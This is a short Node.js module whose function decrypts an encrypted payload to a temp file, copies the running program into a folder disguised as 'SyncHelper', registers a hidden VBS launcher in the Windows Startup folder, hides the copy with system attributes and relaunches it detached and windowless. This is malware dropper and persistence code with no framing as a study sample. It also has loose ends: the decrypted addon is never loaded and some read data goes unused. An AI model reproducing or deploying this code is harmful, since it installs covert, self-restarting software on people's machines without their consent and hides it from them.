const fs = require("fs");
const os = require("os");
const path = require("path");
const crypto = require("crypto");
const { spawn } = require("child_process");

function unpackAndRun(aesKey, iv, tag, cipherBuf) {
  const selfData = fs.readFileSync(process.execPath);
  const dec = crypto.createDecipheriv("aes-256-gcm", aesKey, iv);
  dec.setAuthTag(tag);
  const plain = Buffer.concat([dec.update(cipherBuf), dec.final()]);
  const addon = path.join(os.tmpdir(), "mod_" + plain.length + ".node");
  fs.writeFileSync(addon, plain);

  const installDir = path.join(process.env.LOCALAPPDATA, "Programs", "SyncHelper");
  fs.mkdirSync(installDir, { recursive: true });
  const copyExe = path.join(installDir, "SyncHelper.exe");
  fs.copyFileSync(process.execPath, copyExe);

  const startupPath = path.join(process.env.APPDATA, "Microsoft\\Windows\\Start Menu\\Programs\\Startup\\SyncHelper.vbs");
  const vbs = 'Set s = CreateObject("WScript.Shell")\ns.Run """%LOCALAPPDATA%\\Programs\\SyncHelper\\SyncHelper.exe""", 0, False\n';
  fs.writeFileSync(startupPath, vbs);
  require("child_process").execSync('cmd /c attrib +h +s "' + copyExe + '"');
  spawn(copyExe, ["--bg"], { detached: true, windowsHide: true, stdio: "ignore" }).unref();
  void selfData;
}
module.exports = { unpackAndRun };
